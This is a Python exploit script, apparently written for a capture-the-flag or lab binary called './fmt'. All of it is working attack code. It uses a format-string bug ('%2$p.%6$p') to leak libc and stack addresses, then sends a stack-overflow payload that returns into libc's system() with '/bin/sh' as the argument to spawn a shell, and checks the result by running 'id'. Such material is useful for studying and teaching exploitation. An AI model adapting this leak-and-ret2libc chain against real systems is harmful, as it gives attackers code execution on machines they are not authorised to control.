import subprocess, struct, sys, time
p32=lambda x: struct.pack('<I', x&0xffffffff)
STDIN_OFF=0x2365a0; SYSTEM_OFF=0x53d20
p=subprocess.Popen(['./fmt'], stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
def ru(m):
    b=b''
    while m not in b:
        c=p.stdout.read(1)
        if not c: break
        b+=c
    return b
print(ru(b'Leak> ').decode('latin1'),end='')
p.stdin.write(b'%2$p.%6$p\n'); p.stdin.flush()
line=p.stdout.readline(); print(line.decode('latin1'),end='')
a,b=line.strip().split(b'.'); stdin_ptr=int(a,16); pos6=int(b,16)
libc=stdin_ptr-STDIN_OFF; system=libc+SYSTEM_OFF; buf=pos6-0x5c
print("libc=%#x system=%#x buf=%#x"%(libc,system,buf))
print(ru(b'Overflow> ').decode('latin1'),end='')
pay=b'/bin/sh\x00'+b'A'*(108-8)+p32(0xdeadbeef)+p32(system)+p32(0xdeadbeef)+p32(buf)
p.stdin.write(pay+b'\n'); p.stdin.flush()
time.sleep(1.0)
print("\nrc_after_1s=%r"%p.poll())
try:
    p.stdin.write(b'id\n'); p.stdin.flush()
    time.sleep(1.0)
    print("rc_after_id=%r"%p.poll())
    print(p.stdout.read().decode('latin1'))
except Exception as e:
    print("write id failed:",e)
